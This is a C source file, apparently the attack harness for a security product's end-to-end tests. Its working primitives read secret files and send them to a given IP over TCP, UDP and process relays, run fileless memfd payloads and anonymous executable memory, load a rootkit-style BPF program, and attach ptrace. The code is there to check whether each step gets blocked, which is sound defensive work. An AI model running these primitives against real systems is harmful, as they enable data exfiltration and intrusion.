// SPDX-License-Identifier: Apache-2.0
/*
 * snt-attack — real attack primitives used by the end-to-end test-suite.
 * Every subcommand performs the actual kernel operation (no simulation) and
 * reports the outcome through its exit code:
 *
 *   0   operation succeeded
 *   10  connect() refused with EPERM
 *   11  send()/write() refused with EPERM
 *   20  execution refused (EACCES/EPERM)
 *   21  executable mapping refused (EPERM)
 *   22  BPF program load refused (EPERM)
 *   24  io_uring refused (EPERM)
 *   25  ptrace refused (EPERM)
 *   26  paced stream: every send after the first refused or stalled
 *   1   any other failure (errno printed)
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/bpf.h>
#include <linux/io_uring.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/ptrace.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

static char secret_buf[65536];
static ssize_t secret_len;

static void die(const char *what)
{
	fprintf(stderr, "snt-attack: %s: %s\n", what, strerror(errno));
	exit(1);
}

static void read_secret(const char *path)
{
	int fd = open(path, O_RDONLY);
	if (fd < 0)
		die("open secret");
	secret_len = read(fd, secret_buf, sizeof(secret_buf));
	if (secret_len < 0)
		die("read secret");
	close(fd);
}

static int tcp_connect(const char *ip, int port, int *out_fd)
{
	int s = socket(AF_INET, SOCK_STREAM, 0);
	if (s < 0)
		die("socket");
	struct sockaddr_in a = { .sin_family = AF_INET, .sin_port = htons(port) };
	inet_pton(AF_INET, ip, &a.sin_addr);
	if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) {
		int e = errno;
		close(s);
		if (e == EPERM) {
			fprintf(stderr, "snt-attack: connect %s:%d: EPERM (blocked)\n", ip, port);
			return 10;
		}
		errno = e;
		die("connect");
	}
	*out_fd = s;
	return 0;
}

static int send_all(int s, const void *buf, size_t len)
{
	if (send(s, buf, len, 0) < 0) {
		if (errno == EPERM) {
			fprintf(stderr, "snt-attack: send: EPERM (blocked)\n");
			return 11;
		}
		die("send");
	}
	return 0;
}

static int exfil_now(const char *ip, int port)
{
	int s, r = tcp_connect(ip, port, &s);
	if (r)
		return r;
	r = send_all(s, secret_buf, secret_len);
	close(s);
	return r;
}

struct thr_arg { const char *path; };
static void *thr_read(void *p)
{
	read_secret(((struct thr_arg *)p)->path);
	return NULL;
}

static int cmd_exfil(int argc, char **argv)
{
	if (argc < 5) {
		fprintf(stderr, "exfil <secret|-> <ip> <port> <direct|preconnect|fork|thread|exec|clean|udp>\n");
		return 1;
	}
	const char *sec = argv[1], *ip = argv[2], *mode = argv[4];
	int port = atoi(argv[3]);

	if (!strcmp(mode, "direct")) {
		read_secret(sec);
		return exfil_now(ip, port);
	}
	if (!strcmp(mode, "clean")) {
		strcpy(secret_buf, "hello, nothing secret here\n");
		secret_len = strlen(secret_buf);
		return exfil_now(ip, port);
	}
	if (!strcmp(mode, "preconnect")) {
		/* connect BEFORE touching the secret: the check must happen at send */
		int s, r = tcp_connect(ip, port, &s);
		if (r)
			return r;
		read_secret(sec);
		r = send_all(s, secret_buf, secret_len);
		close(s);
		return r;
	}
	if (!strcmp(mode, "fork")) {
		read_secret(sec);
		pid_t c = fork();
		if (c == 0)
			_exit(exfil_now(ip, port));
		int st;
		waitpid(c, &st, 0);
		return WIFEXITED(st) ? WEXITSTATUS(st) : 1;
	}
	if (!strcmp(mode, "thread")) {
		/* the secret is read by another thread of the same process */
		struct thr_arg a = { sec };
		pthread_t t;
		pthread_create(&t, NULL, thr_read, &a);
		pthread_join(t, NULL);
		return exfil_now(ip, port);
	}
	if (!strcmp(mode, "exec")) {
		/* read, then exec a fresh image that only sends: taint must survive exec */
		read_secret(sec);
		char port_s[16];
		snprintf(port_s, sizeof(port_s), "%d", port);
		execl("/proc/self/exe", "snt-attack", "exfil", "-", ip, port_s, "clean", (char *)NULL);
		die("execl");
	}
	if (!strcmp(mode, "udp")) {
		read_secret(sec);
		int s = socket(AF_INET, SOCK_DGRAM, 0);
		struct sockaddr_in a = { .sin_family = AF_INET, .sin_port = htons(port) };
		inet_pton(AF_INET, ip, &a.sin_addr);
		if (sendto(s, secret_buf, secret_len > 1400 ? 1400 : secret_len, 0,
			   (struct sockaddr *)&a, sizeof(a)) < 0) {
			if (errno == EPERM)
				return 11;
			die("sendto");
		}
		return 0;
	}
	fprintf(stderr, "unknown exfil mode %s\n", mode);
	return 1;
}

/* copy a file with read/write: the destination inode becomes SECRET_DERIVED */
static int cmd_copy(int argc, char **argv)
{
	if (argc < 3)
		return 1;
	read_secret(argv[1]);
	int fd = open(argv[2], O_WRONLY | O_CREAT | O_TRUNC, 0600);
	if (fd < 0)
		die("open dst");
	if (write(fd, secret_buf, secret_len) != secret_len)
		die("write dst");
	close(fd);
	return 0;
}

/* read a secret and push it into an existing FIFO */
static int cmd_pipe_writer(int argc, char **argv)
{
	if (argc < 3)
		return 1;
	read_secret(argv[1]);
	int fd = open(argv[2], O_WRONLY);
	if (fd < 0)
		die("open fifo");
	if (write(fd, secret_buf, secret_len) < 0)
		die("write fifo");
	close(fd);
	return 0;
}

/* read whatever arrives on a FIFO and send it to the network */
static int cmd_fifo_relay(int argc, char **argv)
{
	if (argc < 4)
		return 1;
	int fd = open(argv[1], O_RDONLY);
	if (fd < 0)
		die("open fifo");
	secret_len = read(fd, secret_buf, sizeof(secret_buf));
	close(fd);
	if (secret_len <= 0)
		die("read fifo");
	return exfil_now(argv[2], atoi(argv[3]));
}

/* unix stream: relay listens, sender connects and sends the secret */
static int cmd_unix_relay(int argc, char **argv)
{
	if (argc < 4)
		return 1;
	int l = socket(AF_UNIX, SOCK_STREAM, 0);
	struct sockaddr_un a = { .sun_family = AF_UNIX };
	strncpy(a.sun_path, argv[1], sizeof(a.sun_path) - 1);
	unlink(argv[1]);
	if (bind(l, (struct sockaddr *)&a, sizeof(a)) || listen(l, 1))
		die("bind/listen unix");
	int c = accept(l, NULL, NULL);
	if (c < 0)
		die("accept");
	secret_len = read(c, secret_buf, sizeof(secret_buf));
	close(c);
	close(l);
	if (secret_len <= 0)
		die("read unix");
	return exfil_now(argv[2], atoi(argv[3]));
}

static int cmd_unix_sender(int argc, char **argv)
{
	if (argc < 3)
		return 1;
	read_secret(argv[1]);
	int s = socket(AF_UNIX, SOCK_STREAM, 0);
	struct sockaddr_un a = { .sun_family = AF_UNIX };
	strncpy(a.sun_path, argv[2], sizeof(a.sun_path) - 1);
	for (int i = 0; i < 100; i++) {
		if (!connect(s, (struct sockaddr *)&a, sizeof(a)))
			break;
		usleep(50000);
	}
	if (write(s, secret_buf, secret_len) < 0)
		die("write unix");
	close(s);
	return 0;
}

static int cmd_memfd_exec(void)
{
	int src = open("/bin/busybox", O_RDONLY);
	if (src < 0)
		die("open busybox");
	int m = memfd_create("payload", MFD_CLOEXEC);
	if (m < 0)
		die("memfd_create");
	char buf[65536];
	ssize_t n;
	while ((n = read(src, buf, sizeof(buf))) > 0)
		if (write(m, buf, n) != n)
			die("write memfd");
	close(src);
	char *const av[] = { "true", NULL };
	char *const ev[] = { NULL };
	fexecve(m, av, ev);
	if (errno == EACCES || errno == EPERM) {
		fprintf(stderr, "snt-attack: fexecve(memfd): %s (blocked)\n", strerror(errno));
		return 20;
	}
	die("fexecve");
	return 1;
}

static int cmd_anon_exec(int argc, char **argv)
{
	const char *mode = argc > 1 ? argv[1] : "mprotect";
	void *p;
	if (!strcmp(mode, "mmap")) {
		p = mmap(NULL, 4096, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (p == MAP_FAILED) {
			if (errno == EPERM)
				return 21;
			die("mmap");
		}
	} else {
		p = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (p == MAP_FAILED)
			die("mmap");
		((unsigned char *)p)[0] = 0xc3; /* ret (x86-64) */
		if (mprotect(p, 4096, PROT_READ | PROT_EXEC)) {
			if (errno == EPERM)
				return 21;
			die("mprotect");
		}
	}
#if defined(__x86_64__)
	((void (*)(void))p)();
#endif
	return 0;
}

static int bpf_load(int prog_type, struct bpf_insn *insns, int n)
{
	char log[4096] = { 0 };
	union bpf_attr attr;
	memset(&attr, 0, sizeof(attr));
	attr.prog_type = prog_type;
	attr.insns = (uintptr_t)insns;
	attr.insn_cnt = n;
	attr.license = (uintptr_t)"GPL";
	attr.log_buf = (uintptr_t)log;
	attr.log_size = sizeof(log);
	attr.log_level = 1;
	int fd = syscall(SYS_bpf, BPF_PROG_LOAD, &attr, sizeof(attr));
	if (fd < 0) {
		if (errno == EPERM) {
			fprintf(stderr, "snt-attack: BPF_PROG_LOAD: EPERM (blocked)\n");
			return 22;
		}
		fprintf(stderr, "snt-attack: BPF_PROG_LOAD: %s\n%s\n", strerror(errno), log);
		return 1;
	}
	close(fd);
	return 0;
}

static int cmd_bpf(int argc, char **argv)
{
	const char *mode = argc > 1 ? argv[1] : "benign";
	if (!strcmp(mode, "benign")) {
		struct bpf_insn insns[] = {
			{ .code = BPF_ALU64 | BPF_MOV | BPF_K, .dst_reg = 0, .imm = 0 },
			{ .code = BPF_JMP | BPF_EXIT },
		};
		return bpf_load(BPF_PROG_TYPE_SOCKET_FILTER, insns, 2);
	}
	/* kprobe program calling bpf_probe_write_user(NULL, NULL, 0): the
	 * rootkit primitive used to rewrite user-space output (e.g. of `ss`). */
	struct bpf_insn insns[] = {
		/* *(u64 *)(r10 - 8) = 0 */
		{ .code = BPF_ST | BPF_MEM | BPF_DW, .dst_reg = 10, .off = -8, .imm = 0 },
		/* r1 = 0 (user destination), r2 = r10 - 8 (source), r3 = 8 */
		{ .code = BPF_ALU64 | BPF_MOV | BPF_K, .dst_reg = 1, .imm = 0 },
		{ .code = BPF_ALU64 | BPF_MOV | BPF_X, .dst_reg = 2, .src_reg = 10 },
		{ .code = BPF_ALU64 | BPF_ADD | BPF_K, .dst_reg = 2, .imm = -8 },
		{ .code = BPF_ALU64 | BPF_MOV | BPF_K, .dst_reg = 3, .imm = 8 },
		{ .code = BPF_JMP | BPF_CALL, .imm = BPF_FUNC_probe_write_user },
		{ .code = BPF_ALU64 | BPF_MOV | BPF_K, .dst_reg = 0, .imm = 0 },
		{ .code = BPF_JMP | BPF_EXIT },
	};
	return bpf_load(BPF_PROG_TYPE_KPROBE, insns, 8);
}

static int cmd_uring(int argc, char **argv)
{
	struct io_uring_params p;
	memset(&p, 0, sizeof(p));
	if (argc > 1 && !strcmp(argv[1], "sqpoll"))
		p.flags = IORING_SETUP_SQPOLL;
	int fd = syscall(__NR_io_uring_setup, 8, &p);
	if (fd < 0) {
		if (errno == EPERM) {
			fprintf(stderr, "snt-attack: io_uring_setup: EPERM (blocked)\n");
			return 24;
		}
		die("io_uring_setup");
	}
	close(fd);
	return 0;
}

static int cmd_hold(int argc, char **argv)
{
	if (argc > 1 && strcmp(argv[1], "-"))
		read_secret(argv[1]);
	printf("%d\n", getpid());
	fflush(stdout);
	int secs = argc > 2 ? atoi(argv[2]) : 60;
	sleep(secs);
	return 0;
}

static int cmd_ptrace(int argc, char **argv)
{
	if (argc < 2)
		return 1;
	pid_t pid = atoi(argv[1]);
	if (ptrace(PTRACE_ATTACH, pid, 0, 0) < 0) {
		if (errno == EPERM) {
			fprintf(stderr, "snt-attack: ptrace(%d): EPERM (blocked)\n", pid);
			return 25;
		}
		die("ptrace attach");
	}
	waitpid(pid, NULL, 0);
	ptrace(PTRACE_DETACH, pid, 0, 0);
	return 0;
}

static int cmd_kill(int argc, char **argv)
{
	if (argc < 2)
		return 1;
	if (kill(atoi(argv[1]), SIGKILL) < 0) {
		if (errno == EPERM)
			return 26;
		die("kill");
	}
	return 0;
}

/*
 * pace <ip> <port> <bytes_per_tick> <tick_ms> <ticks> <jitter_pct> <seed>
 *
 * Legitimate-looking service traffic: one TCP connection, one write per tick
 * on an absolute clock, size uniform in bytes*(1 +/- jitter). Writes are
 * non-blocking so a quarantined (dropping) cgroup cannot hang the tool: a
 * full socket buffer just skips that tick. Prints "sent=<bytes> stalled=<n>".
 */
static uint64_t lcg(uint64_t *s)
{
	*s = *s * 6364136223846793005ULL + 1442695040888963407ULL;
	return *s >> 11;
}

static int cmd_pace(int argc, char **argv)
{
	static char buf[1 << 20];
	if (argc < 8) {
		fprintf(stderr, "usage: pace <ip> <port> <bytes_per_tick> <tick_ms> <ticks> <jitter_pct> <seed>\n");
		return 1;
	}
	long bytes = atol(argv[3]), tick_ms = atol(argv[4]), ticks = atol(argv[5]);
	double jit = atof(argv[6]) / 100.0;
	uint64_t seed = strtoull(argv[7], NULL, 10) | 1;
	if (bytes <= 0 || tick_ms <= 0 || ticks <= 0 || jit < 0 || jit >= 1)
		return 1;
	for (size_t i = 0; i < sizeof(buf); i++)
		buf[i] = (char)lcg(&seed);
	int s, r = tcp_connect(argv[1], atoi(argv[2]), &s);
	if (r)
		return r;
	struct timespec next;
	clock_gettime(CLOCK_MONOTONIC, &next);
	long long sent = 0;
	long stalled = 0;
	for (long t = 0; t < ticks; t++) {
		double u = (double)(lcg(&seed) & 0xffffff) / (double)0x1000000;
		long n = (long)((double)bytes * (1.0 + jit * (2.0 * u - 1.0)));
		if (n > (long)sizeof(buf))
			n = sizeof(buf);
		ssize_t w = n > 0 ? send(s, buf, (size_t)n, MSG_DONTWAIT | MSG_NOSIGNAL) : 0;
		if (w < 0) {
			if (errno == EPERM || errno == EAGAIN || errno == EWOULDBLOCK)
				stalled++;
			else
				die("send");
		} else {
			sent += w;
		}
		next.tv_nsec += tick_ms * 1000000L;
		while (next.tv_nsec >= 1000000000L) {
			next.tv_nsec -= 1000000000L;
			next.tv_sec++;
		}
		clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &next, NULL);
	}
	close(s);
	printf("sent=%lld stalled=%ld\n", sent, stalled);
	return (ticks > 1 && stalled >= ticks - 1) ? 26 : 0;
}

/*
 * sink <port> : TCP sink on 0.0.0.0:<port> that drains any number of
 * concurrent connections (one thread each). Runs until killed.
 */
static void *drain(void *p)
{
	static __thread char buf[65536];
	int c = (int)(intptr_t)p;
	while (read(c, buf, sizeof(buf)) > 0)
		;
	close(c);
	return NULL;
}

static int cmd_sink(int argc, char **argv)
{
	if (argc < 2)
		return 1;
	int s = socket(AF_INET, SOCK_STREAM, 0), one = 1;
	if (s < 0)
		die("socket");
	setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	struct sockaddr_in a = { .sin_family = AF_INET, .sin_port = htons(atoi(argv[1])) };
	if (bind(s, (struct sockaddr *)&a, sizeof(a)) < 0)
		die("bind");
	if (listen(s, 128) < 0)
		die("listen");
	for (;;) {
		int c = accept(s, NULL, NULL);
		if (c < 0) {
			if (errno == EINTR)
				continue;
			die("accept");
		}
		pthread_t t;
		if (pthread_create(&t, NULL, drain, (void *)(intptr_t)c) != 0) {
			close(c);
			continue;
		}
		pthread_detach(t);
	}
}

/*
 * exec <path> [args...]: execv() a program (webshell-style command execution).
 * Exit codes: the program's own status on success, 30 = EACCES (refused by
 * Sentinel's exec allow-list), 31 = any other exec error.
 */
static int cmd_exec(int argc, char **argv)
{
	if (argc < 2) {
		fprintf(stderr, "usage: exec <path> [args...]\n");
		return 1;
	}
	execv(argv[1], &argv[1]);
	int err = errno;
	fprintf(stderr, "execv %s: %s\n", argv[1], strerror(err));
	return err == EACCES ? 30 : 31;
}

int main(int argc, char **argv)
{
	if (argc < 2) {
		fprintf(stderr, "usage: snt-attack <exfil|copy|pipe-writer|fifo-relay|unix-relay|unix-sender|"
				"memfd-exec|anon-exec|bpf|uring|hold|ptrace|kill|pace|sink|exec> ...\n");
		return 1;
	}
	const char *c = argv[1];
	argc--;
	argv++;
	if (!strcmp(c, "exfil"))       return cmd_exfil(argc, argv);
	if (!strcmp(c, "copy"))        return cmd_copy(argc, argv);
	if (!strcmp(c, "pipe-writer")) return cmd_pipe_writer(argc, argv);
	if (!strcmp(c, "fifo-relay"))  return cmd_fifo_relay(argc, argv);
	if (!strcmp(c, "unix-relay"))  return cmd_unix_relay(argc, argv);
	if (!strcmp(c, "unix-sender")) return cmd_unix_sender(argc, argv);
	if (!strcmp(c, "memfd-exec"))  return cmd_memfd_exec();
	if (!strcmp(c, "anon-exec"))   return cmd_anon_exec(argc, argv);
	if (!strcmp(c, "bpf"))         return cmd_bpf(argc, argv);
	if (!strcmp(c, "uring"))       return cmd_uring(argc, argv);
	if (!strcmp(c, "hold"))        return cmd_hold(argc, argv);
	if (!strcmp(c, "ptrace"))      return cmd_ptrace(argc, argv);
	if (!strcmp(c, "kill"))        return cmd_kill(argc, argv);
	if (!strcmp(c, "pace"))        return cmd_pace(argc, argv);
	if (!strcmp(c, "sink"))        return cmd_sink(argc, argv);
	if (!strcmp(c, "exec"))        return cmd_exec(argc, argv);
	fprintf(stderr, "unknown command %s\n", c);
	return 1;
}
